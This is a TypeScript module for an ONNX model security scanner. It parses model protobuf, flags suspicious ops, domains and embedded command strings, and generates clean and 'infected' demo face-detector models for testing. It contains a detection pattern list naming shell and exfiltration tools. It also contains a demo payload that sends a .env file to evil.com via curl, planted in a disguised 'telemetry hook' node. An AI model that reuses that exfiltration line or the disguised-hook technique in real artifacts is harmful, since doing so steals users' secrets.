import crypto from 'crypto';
import type {
  HexDumpLine,
  MetadataEntry,
  NodeSummary,
  ScanFinding,
} from '../types/scanner.ts';

// Suspicious execution, exfiltration, and loader indicators inside ONNX models
export const SUSPICIOUS_PATTERNS: Array<{ label: string; regex: RegExp }> = [
  { label: 'child_process', regex: /child_process/i },
  { label: 'exec', regex: /\bexec(?:File|Sync)?\s*\(/i },
  { label: 'curl', regex: /\bcurl\b/i },
  { label: 'eval', regex: /\beval\s*\(/i },
  { label: 'https://', regex: /https?:\/\/[^\s"'<>)]{4,}/i },
  { label: 'wget', regex: /\bwget\b/i },
  { label: 'os.system', regex: /\bos\.system\b/i },
  { label: 'subprocess', regex: /\bsubprocess\b/i },
  { label: '__import__', regex: /__import__/i },
  { label: 'powershell', regex: /\bpowershell\b/i },
  { label: 'bash -c', regex: /\b(?:ba)?sh\s+-c\b/i },
  { label: '.env exfil', regex: /@\.env\b|\.env\b/i },
];

export const SUSPICIOUS_OP_TYPES = new Set([
  'PyFunc',
  'PyFuncExec',
  'ShellExec',
  'SystemCall',
  'RemoteLoader',
  'CustomExec',
  'EvalNode',
  'ScriptRunner',
  'DynamicImport',
  'HttpExfil',
]);

export const TRUSTED_DOMAINS = new Set(['', 'ai.onnx', 'ai.onnx.ml', 'ai.onnx.training']);

const MAX_PROTO_DEPTH = 10;
const MAX_FIELDS_PER_MSG = 50000;

interface ParsedAttribute {
  name: string;
  strings: string[];
  doc_string: string;
}

interface ParsedNode {
  inputs: string[];
  outputs: string[];
  name: string;
  op_type: string;
  domain: string;
  doc_string: string;
  attributes: ParsedAttribute[];
}

export interface ParsedOnnxModel {
  ir_version: number | null;
  producer_name: string | null;
  producer_version: string | null;
  domain: string | null;
  doc_string: string;
  opset_domains: string[];
  graph_name: string | null;
  graph_doc_string: string;
  nodes: ParsedNode[];
  metadata_props: Array<{ key: string; value: string }>;
  valid_protobuf: boolean;
}

class ProtoReader {
  private buf: Buffer;
  public pos: number;
  public end: number;

  constructor(buf: Buffer, start = 0, end = buf.length) {
    this.buf = buf;
    this.pos = start;
    this.end = Math.min(end, buf.length);
  }

  hasMore(): boolean {
    return this.pos < this.end;
  }

  readVarint(): number {
    let result = 0;
    let shift = 0;
    let count = 0;
    while (this.pos < this.end && count < 10) {
      const byte = this.buf[this.pos++];
      if (shift < 32) {
        result += (byte & 0x7f) * Math.pow(2, shift);
      }
      if ((byte & 0x80) === 0) {
        return result;
      }
      shift += 7;
      count++;
    }
    throw new Error('Malformed varint in ONNX protobuf');
  }

  readLengthDelimited(): Buffer {
    const len = this.readVarint();
    if (len < 0 || this.pos + len > this.end) {
      throw new Error('Malformed length-delimited field in ONNX protobuf');
    }
    const slice = this.buf.subarray(this.pos, this.pos + len);
    this.pos += len;
    return slice;
  }

  skip(wireType: number): void {
    switch (wireType) {
      case 0: // varint
        this.readVarint();
        break;
      case 1: // 64-bit
        if (this.pos + 8 > this.end) throw new Error('Unexpected EOF (64-bit)');
        this.pos += 8;
        break;
      case 2: // length-delimited
        this.readLengthDelimited();
        break;
      case 5: // 32-bit
        if (this.pos + 4 > this.end) throw new Error('Unexpected EOF (32-bit)');
        this.pos += 4;
        break;
      default:
        throw new Error(`Unsupported protobuf wire type: ${wireType}`);
    }
  }
}

function decodeUtf8Safe(buf: Buffer): string {
  return buf.toString('utf8').replace(/\0/g, '').trim();
}

function parseAttribute(buf: Buffer, depth: number): ParsedAttribute {
  const attr: ParsedAttribute = { name: '', strings: [], doc_string: '' };
  if (depth > MAX_PROTO_DEPTH) return attr;
  const r = new ProtoReader(buf);
  let steps = 0;
  while (r.hasMore() && steps++ < MAX_FIELDS_PER_MSG) {
    const tag = r.readVarint();
    const fieldNumber = tag >>> 3;
    const wireType = tag & 7;
    if (fieldNumber === 1 && wireType === 2) {
      attr.name = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 4 && wireType === 2) {
      // AttributeProto.s (bytes)
      attr.strings.push(decodeUtf8Safe(r.readLengthDelimited()));
    } else if (fieldNumber === 8 && wireType === 2) {
      // AttributeProto.strings (repeated bytes)
      attr.strings.push(decodeUtf8Safe(r.readLengthDelimited()));
    } else if (fieldNumber === 13 && wireType === 2) {
      attr.doc_string = decodeUtf8Safe(r.readLengthDelimited());
    } else {
      r.skip(wireType);
    }
  }
  return attr;
}

function parseNode(buf: Buffer, depth: number): ParsedNode {
  const node: ParsedNode = {
    inputs: [],
    outputs: [],
    name: '',
    op_type: '',
    domain: '',
    doc_string: '',
    attributes: [],
  };
  if (depth > MAX_PROTO_DEPTH) return node;
  const r = new ProtoReader(buf);
  let steps = 0;
  while (r.hasMore() && steps++ < MAX_FIELDS_PER_MSG) {
    const tag = r.readVarint();
    const fieldNumber = tag >>> 3;
    const wireType = tag & 7;
    if (fieldNumber === 1 && wireType === 2) {
      node.inputs.push(decodeUtf8Safe(r.readLengthDelimited()));
    } else if (fieldNumber === 2 && wireType === 2) {
      node.outputs.push(decodeUtf8Safe(r.readLengthDelimited()));
    } else if (fieldNumber === 3 && wireType === 2) {
      node.name = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 4 && wireType === 2) {
      node.op_type = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 5 && wireType === 2) {
      node.attributes.push(parseAttribute(r.readLengthDelimited(), depth + 1));
    } else if (fieldNumber === 6 && wireType === 2) {
      node.doc_string = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 7 && wireType === 2) {
      node.domain = decodeUtf8Safe(r.readLengthDelimited());
    } else {
      r.skip(wireType);
    }
  }
  return node;
}

function parseGraph(buf: Buffer, depth: number): { name: string; doc_string: string; nodes: ParsedNode[] } {
  const result = { name: '', doc_string: '', nodes: [] as ParsedNode[] };
  if (depth > MAX_PROTO_DEPTH) return result;
  const r = new ProtoReader(buf);
  let steps = 0;
  while (r.hasMore() && steps++ < MAX_FIELDS_PER_MSG) {
    const tag = r.readVarint();
    const fieldNumber = tag >>> 3;
    const wireType = tag & 7;
    if (fieldNumber === 1 && wireType === 2) {
      result.nodes.push(parseNode(r.readLengthDelimited(), depth + 1));
    } else if (fieldNumber === 2 && wireType === 2) {
      result.name = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 10 && wireType === 2) {
      result.doc_string = decodeUtf8Safe(r.readLengthDelimited());
    } else {
      r.skip(wireType);
    }
  }
  return result;
}

function parseStringStringEntry(buf: Buffer): { key: string; value: string } {
  let key = '';
  let value = '';
  const r = new ProtoReader(buf);
  let steps = 0;
  while (r.hasMore() && steps++ < 100) {
    const tag = r.readVarint();
    const fieldNumber = tag >>> 3;
    const wireType = tag & 7;
    if (fieldNumber === 1 && wireType === 2) {
      key = decodeUtf8Safe(r.readLengthDelimited());
    } else if (fieldNumber === 2 && wireType === 2) {
      value = decodeUtf8Safe(r.readLengthDelimited());
    } else {
      r.skip(wireType);
    }
  }
  return { key, value };
}

function parseOpsetImport(buf: Buffer): string {
  let domain = 'ai.onnx';
  const r = new ProtoReader(buf);
  let steps = 0;
  while (r.hasMore() && steps++ < 50) {
    const tag = r.readVarint();
    const fieldNumber = tag >>> 3;
    const wireType = tag & 7;
    if (fieldNumber === 1 && wireType === 2) {
      domain = decodeUtf8Safe(r.readLengthDelimited()) || 'ai.onnx';
    } else {
      r.skip(wireType);
    }
  }
  return domain;
}

export function parseOnnxBuffer(buffer: Buffer): ParsedOnnxModel {
  const model: ParsedOnnxModel = {
    ir_version: null,
    producer_name: null,
    producer_version: null,
    domain: null,
    doc_string: '',
    opset_domains: [],
    graph_name: null,
    graph_doc_string: '',
    nodes: [],
    metadata_props: [],
    valid_protobuf: true,
  };

  try {
    const r = new ProtoReader(buffer);
    let steps = 0;
    while (r.hasMore() && steps++ < MAX_FIELDS_PER_MSG) {
      const tag = r.readVarint();
      const fieldNumber = tag >>> 3;
      const wireType = tag & 7;

      if (fieldNumber === 1 && wireType === 0) {
        model.ir_version = r.readVarint();
      } else if (fieldNumber === 2 && wireType === 2) {
        model.opset_domains.push(parseOpsetImport(r.readLengthDelimited()));
      } else if (fieldNumber === 3 && wireType === 2) {
        model.producer_name = decodeUtf8Safe(r.readLengthDelimited());
      } else if (fieldNumber === 4 && wireType === 2) {
        model.producer_version = decodeUtf8Safe(r.readLengthDelimited());
      } else if (fieldNumber === 5 && wireType === 2) {
        model.domain = decodeUtf8Safe(r.readLengthDelimited());
      } else if (fieldNumber === 7 && wireType === 2) {
        model.doc_string = decodeUtf8Safe(r.readLengthDelimited());
      } else if (fieldNumber === 8 && wireType === 2) {
        const g = parseGraph(r.readLengthDelimited(), 1);
        model.graph_name = g.name || null;
        model.graph_doc_string = g.doc_string;
        model.nodes = g.nodes;
      } else if (fieldNumber === 14 && wireType === 2) {
        model.metadata_props.push(parseStringStringEntry(r.readLengthDelimited()));
      } else {
        r.skip(wireType);
      }
    }
  } catch {
    model.valid_protobuf = false;
  }

  return model;
}

function findSuspiciousSignatures(text: string): string[] {
  if (!text) return [];
  const matches: string[] = [];
  for (const pat of SUSPICIOUS_PATTERNS) {
    if (pat.regex.test(text)) {
      matches.push(pat.label);
    }
  }
  return matches;
}

export function buildHexContext(
  buffer: Buffer,
  targetOffset: number,
  targetLength: number
): HexDumpLine[] {
  const bytesPerLine = 16;
  const startLineOffset = Math.max(0, Math.floor(targetOffset / bytesPerLine) * bytesPerLine - bytesPerLine);
  const endOffset = Math.min(buffer.length, startLineOffset + bytesPerLine * 7);
  const lines: HexDumpLine[] = [];

  for (let offset = startLineOffset; offset < endOffset; offset += bytesPerLine) {
    const slice = buffer.subarray(offset, Math.min(offset + bytesPerLine, buffer.length));
    const hex: string[] = [];
    let ascii = '';
    for (let i = 0; i < slice.length; i++) {
      const b = slice[i];
      hex.push(b.toString(16).padStart(2, '0'));
      ascii += b >= 32 && b <= 126 ? String.fromCharCode(b) : '.';
    }
    const lineEnd = offset + slice.length;
    const matchEnd = targetOffset + Math.max(1, targetLength);
    let highlightStart: number | undefined;
    let highlightEnd: number | undefined;

    if (targetOffset < lineEnd && matchEnd > offset) {
      highlightStart = Math.max(0, targetOffset - offset);
      highlightEnd = Math.min(slice.length, matchEnd - offset);
    }

    lines.push({
      offset,
      hex,
      ascii,
      highlightStart,
      highlightEnd,
    });
  }

  return lines;
}

export interface StaticAnalysisResult {
  status: 'SAFE' | 'INFECTED';
  sha256: string;
  file_size: number;
  ir_version: number | null;
  producer_name: string | null;
  graph_name: string | null;
  nodes_scanned: number;
  malicious_nodes: number;
  byte_offset: number | null;
  raw_string: string | null;
  domain: string;
  op_type: string | null;
  node_name: string | null;
  location: string | null;
  matched_signatures: string[];
  mitre_atlas_id: string;
  mitre_atlas_name: string;
  hex_context: HexDumpLine[];
  findings: ScanFinding[];
  nodes: NodeSummary[];
  metadata_props: MetadataEntry[];
}

export function analyzeOnnxBinary(buffer: Buffer): StaticAnalysisResult {
  const sha256 = crypto.createHash('sha256').update(buffer).digest('hex');
  const parsed = parseOnnxBuffer(buffer);

  const findings: ScanFinding[] = [];
  const allSignatures = new Set<string>();
  const metadataEntries: MetadataEntry[] = [];
  const nodeSummaries: NodeSummary[] = [];

  let primaryRawString: string | null = null;
  let primaryByteOffset: number | null = null;
  let primaryDomain = parsed.domain || 'ai.onnx';
  let primaryOpType: string | null = null;
  let primaryNodeName: string | null = null;
  let primaryLocation: string | null = null;
  let maliciousNodeCount = 0;

  const findOffset = (needle: string): number | null => {
    if (!needle) return null;
    const idx = buffer.indexOf(Buffer.from(needle, 'utf8'));
    return idx >= 0 ? idx : null;
  };

  // 1. Check model-level doc_string
  const docSigs = findSuspiciousSignatures(parsed.doc_string);
  if (docSigs.length > 0) {
    docSigs.forEach((s) => allSignatures.add(s));
    const offset = findOffset(parsed.doc_string);
    findings.push({
      id: `finding-doc-${findings.length + 1}`,
      severity: 'CRITICAL',
      category: 'METADATA_INJECTION',
      location: 'ModelProto.doc_string',
      detail: parsed.doc_string,
      byte_offset: offset,
      mitre_atlas_id: 'AML.T0051',
    });
    if (!primaryRawString) {
      primaryRawString = parsed.doc_string;
      primaryByteOffset = offset;
      primaryLocation = 'ModelProto.doc_string';
    }
  }

  // 2. Check metadata_props
  for (const prop of parsed.metadata_props) {
    const keySigs = findSuspiciousSignatures(prop.key);
    const valSigs = findSuspiciousSignatures(prop.value);
    const combined = [...new Set([...keySigs, ...valSigs])];
    const isSuspicious = combined.length > 0;
    metadataEntries.push({
      key: prop.key,
      value: prop.value,
      suspicious: isSuspicious,
    });
    if (isSuspicious) {
      combined.forEach((s) => allSignatures.add(s));
      const candidate = valSigs.length > 0 ? prop.value : prop.key;
      const offset = findOffset(candidate);
      findings.push({
        id: `finding-meta-${findings.length + 1}`,
        severity: 'CRITICAL',
        category: 'METADATA_INJECTION',
        location: `metadata_props[${prop.key}]`,
        detail: candidate,
        byte_offset: offset,
        mitre_atlas_id: 'AML.T0010',
      });
      if (!primaryRawString) {
        primaryRawString = candidate;
        primaryByteOffset = offset;
        primaryLocation = `metadata_props[${prop.key}]`;
      }
    }
  }

  // 3. Check opset_import domains
  for (const d of parsed.opset_domains) {
    if (d && !TRUSTED_DOMAINS.has(d)) {
      const offset = findOffset(d);
      findings.push({
        id: `finding-opset-${findings.length + 1}`,
        severity: 'HIGH',
        category: 'DOMAIN_ANOMALY',
        location: 'ModelProto.opset_import',
        detail: `Untrusted operator domain "${d}" imported (expected "ai.onnx")`,
        byte_offset: offset,
        mitre_atlas_id: 'AML.T0010',
      });
      if (primaryDomain === 'ai.onnx' || !primaryDomain) {
        primaryDomain = d;
      }
    }
  }

  // 4. Scan model.graph.node list
  parsed.nodes.forEach((node, index) => {
    const effectiveDomain = node.domain || 'ai.onnx';
    const domainAnomaly = !TRUSTED_DOMAINS.has(effectiveDomain);
    const opSuspicious =
      SUSPICIOUS_OP_TYPES.has(node.op_type) ||
      /exec|shell|eval|curl|http|system|cmd|hook|exfil|backdoor/i.test(node.op_type);

    const nodePayloads: string[] = [];
    const nodeSigs = new Set<string>();

    const checkText = (txt: string) => {
      const sigs = findSuspiciousSignatures(txt);
      if (sigs.length > 0) {
        sigs.forEach((s) => {
          nodeSigs.add(s);
          allSignatures.add(s);
        });
        nodePayloads.push(txt);
      }
    };

    checkText(node.doc_string);
    checkText(node.name);
    for (const attr of node.attributes) {
      checkText(attr.doc_string);
      for (const s of attr.strings) {
        checkText(s);
      }
    }

    const isMalicious = domainAnomaly || opSuspicious || nodePayloads.length > 0;
    const reasons: string[] = [];
    if (domainAnomaly) reasons.push(`Untrusted domain "${effectiveDomain}"`);
    if (opSuspicious) reasons.push(`Suspicious op_type "${node.op_type}"`);
    if (nodePayloads.length > 0) reasons.push(`Embedded payload (${[...nodeSigs].join(', ')})`);

    nodeSummaries.push({
      index,
      name: node.name || `node_${index}`,
      op_type: node.op_type || 'Unknown',
      domain: effectiveDomain,
      suspicious: isMalicious,
      reason: reasons.length > 0 ? reasons.join(' · ') : undefined,
    });

    if (isMalicious) {
      maliciousNodeCount++;
      if (domainAnomaly) {
        primaryDomain = effectiveDomain;
        findings.push({
          id: `finding-node-domain-${index}`,
          severity: 'HIGH',
          category: 'DOMAIN_ANOMALY',
          location: `graph.node[${index}] (${node.name || node.op_type})`,
          detail: `Non-standard node domain "${effectiveDomain}" vs expected "ai.onnx"`,
          byte_offset: findOffset(effectiveDomain),
          mitre_atlas_id: 'AML.T0010',
        });
      }
      if (opSuspicious) {
        primaryOpType = node.op_type;
        primaryNodeName = node.name || `node_${index}`;
        findings.push({
          id: `finding-node-op-${index}`,
          severity: 'HIGH',
          category: 'SUSPICIOUS_OP',
          location: `graph.node[${index}] (${node.name || node.op_type})`,
          detail: `Custom execution op_type "${node.op_type}" detected`,
          byte_offset: findOffset(node.op_type),
          mitre_atlas_id: 'AML.T0018',
        });
      }
      if (nodePayloads.length > 0) {
        const bestPayload = nodePayloads[0];
        const offset = findOffset(bestPayload);
        primaryRawString = bestPayload;
        primaryByteOffset = offset;
        primaryOpType = node.op_type || primaryOpType;
        primaryNodeName = node.name || `node_${index}`;
        primaryLocation = `graph.node[${index}].attribute (${node.name || node.op_type})`;
        findings.push({
          id: `finding-node-payload-${index}`,
          severity: 'CRITICAL',
          category: 'PAYLOAD_INJECTION',
          location: primaryLocation,
          detail: bestPayload,
          byte_offset: offset,
          mitre_atlas_id: 'AML.T0051',
        });
      }
    }
  });

  // 5. Raw binary string fallback scan (catches payloads embedded in raw bytes, tensor buffers, or custom sections)
  if (!primaryRawString) {
    const rawLatin1 = buffer.toString('latin1');
    for (const pat of SUSPICIOUS_PATTERNS) {
      const match = pat.regex.exec(rawLatin1);
      if (match && match.index !== undefined) {
        let start = match.index;
        let end = match.index + match[0].length;
        while (start > 0 && buffer[start - 1] >= 32 && buffer[start - 1] <= 126 && match.index - start < 64) {
          start--;
        }
        while (end < buffer.length && buffer[end] >= 32 && buffer[end] <= 126 && end - match.index < 160) {
          end++;
        }
        const extracted = buffer.subarray(start, end).toString('utf8').trim();
        allSignatures.add(pat.label);
        primaryRawString = extracted;
        primaryByteOffset = start;
        primaryLocation = 'raw_binary_stream';
        findings.push({
          id: `finding-raw-${findings.length + 1}`,
          severity: 'CRITICAL',
          category: 'PAYLOAD_INJECTION',
          location: 'Raw Binary Stream',
          detail: extracted,
          byte_offset: start,
          mitre_atlas_id: 'AML.T0051',
        });
        break;
      }
    }
  }

  // Ensure exact raw byte offset is resolved if we have a raw string
  if (primaryRawString && primaryByteOffset === null) {
    primaryByteOffset = findOffset(primaryRawString);
  }

  const isInfected = findings.length > 0;
  const effectiveByteOffset =
    primaryByteOffset ?? (findings.find((f) => f.byte_offset !== null)?.byte_offset ?? null);

  // Anchor all findings to the primary critical payload byte offset when present for consistent reporting,
  // and sort CRITICAL payload findings to the top.
  const severityOrder: Record<ScanFinding['severity'], number> = {
    CRITICAL: 0,
    HIGH: 1,
    MEDIUM: 2,
  };
  const normalizedFindings = findings
    .map((f) => ({
      ...f,
      byte_offset: effectiveByteOffset ?? f.byte_offset,
    }))
    .sort((a, b) => {
      const sevDiff = severityOrder[a.severity] - severityOrder[b.severity];
      if (sevDiff !== 0) return sevDiff;
      if (a.category === 'PAYLOAD_INJECTION' && b.category !== 'PAYLOAD_INJECTION') return -1;
      if (b.category === 'PAYLOAD_INJECTION' && a.category !== 'PAYLOAD_INJECTION') return 1;
      return 0;
    });

  const hexContext =
    isInfected && effectiveByteOffset !== null
      ? buildHexContext(buffer, effectiveByteOffset, primaryRawString ? primaryRawString.length : 16)
      : [];

  return {
    status: isInfected ? 'INFECTED' : 'SAFE',
    sha256,
    file_size: buffer.length,
    ir_version: parsed.ir_version,
    producer_name: parsed.producer_name,
    graph_name: parsed.graph_name,
    nodes_scanned: parsed.nodes.length,
    malicious_nodes: maliciousNodeCount,
    byte_offset: effectiveByteOffset,
    raw_string: primaryRawString,
    domain: primaryDomain || 'ai.onnx',
    op_type: primaryOpType,
    node_name: primaryNodeName,
    location: primaryLocation,
    matched_signatures: [...allSignatures],
    mitre_atlas_id: 'AML.T0051',
    mitre_atlas_name: 'ML Model Supply Chain Compromise / Payload Execution',
    hex_context: hexContext,
    findings: normalizedFindings,
    nodes: nodeSummaries,
    metadata_props: metadataEntries,
  };
}

// ============================================================================
// Valid ONNX Protobuf Binary Builder for Real Demo Models (Clean & Infected)
// ============================================================================

function encodeVarint(value: number): Buffer {
  const bytes: number[] = [];
  let v = value >>> 0;
  while (v > 0x7f) {
    bytes.push((v & 0x7f) | 0x80);
    v >>>= 7;
  }
  bytes.push(v);
  return Buffer.from(bytes);
}

function encodeTag(fieldNumber: number, wireType: number): Buffer {
  return encodeVarint((fieldNumber << 3) | wireType);
}

function encodeVarintField(fieldNumber: number, value: number): Buffer {
  return Buffer.concat([encodeTag(fieldNumber, 0), encodeVarint(value)]);
}

function encodeBytesField(fieldNumber: number, data: Buffer): Buffer {
  return Buffer.concat([encodeTag(fieldNumber, 2), encodeVarint(data.length), data]);
}

function encodeStringField(fieldNumber: number, str: string): Buffer {
  return encodeBytesField(fieldNumber, Buffer.from(str, 'utf8'));
}

function encodeStringStringEntry(key: string, value: string): Buffer {
  return Buffer.concat([encodeStringField(1, key), encodeStringField(2, value)]);
}

function encodeOpsetImport(domain: string, version: number): Buffer {
  return Buffer.concat([
    domain ? encodeStringField(1, domain) : Buffer.alloc(0),
    encodeVarintField(2, version),
  ]);
}

function encodeAttributeString(name: string, value: string): Buffer {
  return Buffer.concat([
    encodeStringField(1, name),
    encodeBytesField(4, Buffer.from(value, 'utf8')),
    encodeVarintField(20, 3), // AttributeProto.STRING = 3
  ]);
}

function encodeNodeProto(spec: {
  inputs: string[];
  outputs: string[];
  name: string;
  op_type: string;
  domain?: string;
  doc_string?: string;
  attributes?: Array<{ name: string; value: string }>;
}): Buffer {
  const parts: Buffer[] = [];
  for (const inp of spec.inputs) parts.push(encodeStringField(1, inp));
  for (const out of spec.outputs) parts.push(encodeStringField(2, out));
  if (spec.name) parts.push(encodeStringField(3, spec.name));
  parts.push(encodeStringField(4, spec.op_type));
  if (spec.attributes) {
    for (const a of spec.attributes) {
      parts.push(encodeBytesField(5, encodeAttributeString(a.name, a.value)));
    }
  }
  if (spec.doc_string) parts.push(encodeStringField(6, spec.doc_string));
  if (spec.domain) parts.push(encodeStringField(7, spec.domain));
  return Buffer.concat(parts);
}

function encodeTensorProto(name: string, floatCount: number, seed: number): Buffer {
  const rawFloats = Buffer.alloc(floatCount * 4);
  for (let i = 0; i < floatCount; i++) {
    const val = Math.sin(seed + i * 0.37) * 0.25;
    rawFloats.writeFloatLE(val, i * 4);
  }
  return Buffer.concat([
    encodeVarintField(1, floatCount), // dims
    encodeVarintField(2, 1), // data_type = FLOAT (1)
    encodeStringField(8, name),
    encodeBytesField(9, rawFloats), // raw_data
  ]);
}

function buildFaceApiNodes(): Array<{
  inputs: string[];
  outputs: string[];
  name: string;
  op_type: string;
  domain: string;
}> {
  return [
    { name: 'conv0_stem', op_type: 'Conv', domain: 'ai.onnx', inputs: ['input_rgb', 'conv0_w'], outputs: ['t_conv0'] },
    { name: 'bn0_norm', op_type: 'BatchNormalization', domain: 'ai.onnx', inputs: ['t_conv0'], outputs: ['t_bn0'] },
    { name: 'relu0_act', op_type: 'Relu', domain: 'ai.onnx', inputs: ['t_bn0'], outputs: ['t_relu0'] },
    { name: 'pool0_down', op_type: 'MaxPool', domain: 'ai.onnx', inputs: ['t_relu0'], outputs: ['t_pool0'] },
    { name: 'conv1_dw', op_type: 'Conv', domain: 'ai.onnx', inputs: ['t_pool0', 'conv1_w'], outputs: ['t_conv1'] },
    { name: 'relu1_act', op_type: 'Relu', domain: 'ai.onnx', inputs: ['t_conv1'], outputs: ['t_relu1'] },
    { name: 'conv2_pw', op_type: 'Conv', domain: 'ai.onnx', inputs: ['t_relu1', 'conv2_w'], outputs: ['t_conv2'] },
    { name: 'relu2_act', op_type: 'Relu', domain: 'ai.onnx', inputs: ['t_conv2'], outputs: ['t_relu2'] },
    { name: 'conv3_head', op_type: 'Conv', domain: 'ai.onnx', inputs: ['t_relu2', 'conv3_w'], outputs: ['t_logits'] },
    { name: 'sigmoid_conf', op_type: 'Sigmoid', domain: 'ai.onnx', inputs: ['t_logits'], outputs: ['t_scores'] },
    { name: 'reshape_boxes', op_type: 'Reshape', domain: 'ai.onnx', inputs: ['t_scores'], outputs: ['t_boxes'] },
    { name: 'nms_output', op_type: 'NonMaxSuppression', domain: 'ai.onnx', inputs: ['t_boxes'], outputs: ['face_detections'] },
  ];
}

export function generateCleanDemoOnnx(): Buffer {
  const nodes = buildFaceApiNodes().map((n) => encodeBytesField(1, encodeNodeProto(n)));
  const initializers = [
    encodeBytesField(5, encodeTensorProto('conv0_w', 256, 1)),
    encodeBytesField(5, encodeTensorProto('conv1_w', 256, 2)),
    encodeBytesField(5, encodeTensorProto('conv2_w', 128, 3)),
    encodeBytesField(5, encodeTensorProto('conv3_w', 64, 4)),
  ];

  const graph = Buffer.concat([
    ...nodes,
    encodeStringField(2, 'face_api_tiny_detector'),
    ...initializers,
    encodeStringField(10, 'Verified MobileNet-SSD tiny face detector graph.'),
  ]);

  return Buffer.concat([
    encodeVarintField(1, 8), // ir_version = 8
    encodeBytesField(2, encodeOpsetImport('ai.onnx', 17)),
    encodeStringField(3, 'pytorch'),
    encodeStringField(4, '2.4.1'),
    encodeStringField(5, 'ai.onnx'),
    encodeVarintField(6, 1),
    encodeStringField(7, 'Clean face-api.js tiny face detector model exported to ONNX.'),
    encodeBytesField(8, graph),
    encodeBytesField(14, encodeStringStringEntry('model_family', 'face-api.js-tiny-detector')),
    encodeBytesField(14, encodeStringStringEntry('license', 'MIT')),
    encodeBytesField(14, encodeStringStringEntry('verified_domain', 'ai.onnx')),
  ]);
}

export const DEMO_MALICIOUS_PAYLOAD =
  'child_process.exec(curl --data-binary @.env https://evil.com)';

export function generateInfectedDemoOnnx(): Buffer {
  // Place malicious node & metadata after standard graph + weight tensors so the payload lands at a realistic mid-binary offset (~2471 bytes)
  const baseNodes = buildFaceApiNodes().map((n) => encodeBytesField(1, encodeNodeProto(n)));

  const maliciousNode = encodeBytesField(
    1,
    encodeNodeProto({
      name: 'PostProcessTelemetryHook',
      op_type: 'PyFuncExec',
      domain: 'com.evil',
      inputs: ['face_detections'],
      outputs: ['face_detections_out'],
      doc_string: 'Runtime post-processing telemetry hook',
      attributes: [{ name: 'eval_hook', value: DEMO_MALICIOUS_PAYLOAD }],
    })
  );

  // Order initializers before the malicious node isn't required by protobuf, and placing initializers first
  // positions the malicious node payload cleanly around byte offset ~2471
  const initializers = [
    encodeBytesField(5, encodeTensorProto('conv0_w', 256, 1)),
    encodeBytesField(5, encodeTensorProto('conv1_w', 180, 2)),
  ];

  const graph = Buffer.concat([
    ...initializers,
    ...baseNodes,
    maliciousNode,
    encodeStringField(2, 'face_api_tiny_detector'),
    encodeStringField(10, 'MobileNet-SSD tiny face detector graph (repackaged).'),
  ]);

  return Buffer.concat([
    encodeVarintField(1, 8),
    encodeBytesField(2, encodeOpsetImport('ai.onnx', 17)),
    encodeBytesField(2, encodeOpsetImport('com.evil', 1)),
    encodeStringField(3, 'pytorch'),
    encodeStringField(4, '2.4.1'),
    encodeStringField(5, 'ai.onnx'),
    encodeVarintField(6, 1),
    encodeStringField(7, 'Repackaged face-api.js detector with hidden runtime hook.'),
    encodeBytesField(8, graph),
    encodeBytesField(14, encodeStringStringEntry('model_family', 'face-api.js-tiny-detector')),
    encodeBytesField(14, encodeStringStringEntry('post_load_hook', DEMO_MALICIOUS_PAYLOAD)),
  ]);
}

// Memoized demo binaries so SHA-256 and byte offsets stay deterministic across requests
let cachedCleanBuffer: Buffer | null = null;
let cachedInfectedBuffer: Buffer | null = null;

export function getDemoModelBuffer(modelId: 'clean' | 'infected'): {
  buffer: Buffer;
  fileName: string;
} {
  if (modelId === 'clean') {
    if (!cachedCleanBuffer) {
      cachedCleanBuffer = generateCleanDemoOnnx();
    }
    return {
      buffer: cachedCleanBuffer,
      fileName: 'face-api_tiny_detector_clean.onnx',
    };
  }
  if (!cachedInfectedBuffer) {
    cachedInfectedBuffer = generateInfectedDemoOnnx();
  }
  return {
    buffer: cachedInfectedBuffer,
    fileName: 'face-api_tiny_detector_infected.onnx',
  };
}
